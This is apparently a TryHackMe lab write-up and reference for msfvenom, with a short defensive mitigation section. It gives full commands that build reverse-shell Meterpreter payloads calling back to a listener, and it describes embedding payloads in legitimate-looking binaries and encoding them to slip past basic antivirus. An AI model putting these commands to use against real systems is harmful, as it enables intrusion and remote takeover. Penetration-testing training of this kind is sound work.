# Msfvenom — Payload Generation Reference, Format Selection & Staged vs. Stageless

**Category:** Exploitation — Payload Generation (Metasploit Framework)
**Platform:** TryHackMe

## Overview

`msfvenom` is Metasploit's standalone payload generator, combining what used to be two separate tools (`msfpayload` and `msfencode`) into one. This write-up is a practical reference for its core flags, how to discover available payloads/formats/encoders without memorizing them, the distinction between staged and stageless payloads, and a scenario-driven guide to choosing the right payload/format combination for a given delivery context.

## Basic Payload Generation

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.130.88.165 LPORT=4444 -f exe -o shell.exe
```

## The Complete Flag Reference

| Flag | Purpose | Example |
|---|---|---|
| `-p` | Select the payload | `-p linux/x64/meterpreter/reverse_tcp` |
| `-f` | Set the output format | `-f elf`, `-f exe`, `-f raw`, `-f python` |
| `-o` | Write output to a file | `-o payload.exe` |
| `-e` | Select an encoder | `-e x86/shikata_ga_nai` |
| `-i` | Number of encoding iterations | `-i 5` |
| `-b` | Characters to avoid ("bad characters") | `-b '\x00\x0a\x0d'` |
| `-x` | Template binary — inject payload into an existing file | `-x putty.exe` |
| `-k` | Keep the template's original behavior (used with `-x`) | `-k` |
| `-a` | Override architecture | `-a x64` |
| `--platform` | Override platform | `--platform windows` |
| `-n` | Prepend a NOP sled of N bytes | `-n 16` |
| `LHOST=` | Listener IP (a payload option, not a flag) | `LHOST=10.10.14.12` |
| `LPORT=` | Listener port (a payload option, not a flag) | `LPORT=4444` |

## Discovering What's Available (Rather Than Memorizing It)

**List all available payloads:**
```bash
msfvenom -l payloads
```

**Filter for a specific platform + payload type:**
```bash
msfvenom -l payloads | grep linux | grep meterpreter
```

**List output formats:**
```bash
msfvenom -l formats
```

**List encoders:**
```bash
msfvenom -l encoders
```

**List platforms and architectures:**
```bash
msfvenom -l platforms
```

**Check a specific payload's configurable options** before generating it:
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp --list-options
```

## Staged vs. Stageless — Generating Both

**Staged** (note the **slash**: `meterpreter/reverse_tcp`) — a small initial stager is sent first, which then pulls down the larger Meterpreter payload over the established connection:
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=CONNECTION_IP LPORT=4444 -f exe -o staged.exe
```

**Stageless** (note the **underscore**: `meterpreter_reverse_tcp`) — the entire payload, stager included, is bundled into a single self-contained binary with nothing fetched afterward:
```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=CONNECTION_IP LPORT=4444 -f exe -o stageless.exe
```
This naming distinction (`/` vs `_`) matters directly for handler configuration — the `PAYLOAD` value set in `exploit/multi/handler` must match the exact staged-or-stageless variant generated, or the connection silently fails to be recognized.

## Scenario-Driven Payload/Format Selection

| Scenario | Payload | Format | Flag |
|---|---|---|---|
| Windows executable for file drop | `windows/x64/meterpreter_reverse_tcp` | exe | `-f exe` |
| Linux executable for SSH transfer | `linux/x64/meterpreter_reverse_tcp` | elf | `-f elf` |
| PHP web shell for file upload | `php/meterpreter_reverse_tcp` | raw | `-f raw` |
| Python command injection | `cmd/unix/reverse_python` | raw | `-f raw` |
| Shellcode for a custom C exploit | Any Windows/Linux payload | c | `-f c` |
| PowerShell for Windows command execution | `windows/x64/meterpreter_reverse_tcp` | powershell | `-f powershell` |
| Java web application (Tomcat, Jenkins) | `java/meterpreter/reverse_tcp` | war | `-f war` |
| Windows Installer for delivery | `windows/x64/meterpreter_reverse_tcp` | msi | `-f msi` |

## Key Takeaways

- **The `-l` discovery flags (`payloads`, `formats`, `encoders`, `platforms`) should be used routinely rather than relying on memory** — msfvenom's payload/format catalog is large enough, and changes often enough between Metasploit versions, that discovery beats recall.
- **The output format must match the actual delivery/execution context, not just the target OS** — a `war` file for a Java app server and an `msi` installer for Windows are each specifically shaped for how their respective platforms expect to receive and launch code, which is why the scenario table maps *delivery method*, not just OS, to format.
- **The staged/stageless naming convention (`/` vs. `_`) is easy to overlook but has real operational consequences** — beyond payload size and network-behavior differences (a staged payload makes a second connection to fetch its second stage), the exact variant generated must match what the catching handler is configured for.
- **`-x`/`-k` (template injection) let a payload be embedded inside a legitimate-looking existing binary** while preserving that binary's original functionality — a technique directly relevant to social-engineering delivery, where a file needs to look and behave like what it claims to be.
- **`-e`/`-i`/`-b` (encoding, iterations, bad-character avoidance) exist to work around environment-specific constraints** (certain byte values breaking a particular exploit's shellcode, or basic signature-based AV detection) — not as a general-purpose evasion guarantee against modern endpoint security.

## Mitigation (Defensive Perspective)

- Deploy modern EDR/behavioral detection rather than relying on static signature-based antivirus, since encoding/obfuscation flags are specifically designed to evade the latter.
- Monitor for and alert on the creation/execution of common payload artifact formats (unsigned `.exe`/`.msi` from unexpected sources, unexpected `.war` deployments to application servers).
- Apply application allow-listing to prevent execution of unsigned or unexpected binaries, regardless of format.
- Restrict and monitor outbound connections from servers to unusual ports/destinations, to catch the resulting reverse-shell callback even if the initial payload delivery succeeds.

## Tools Used

- **msfvenom** — payload generation, encoding, format conversion, template injection

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
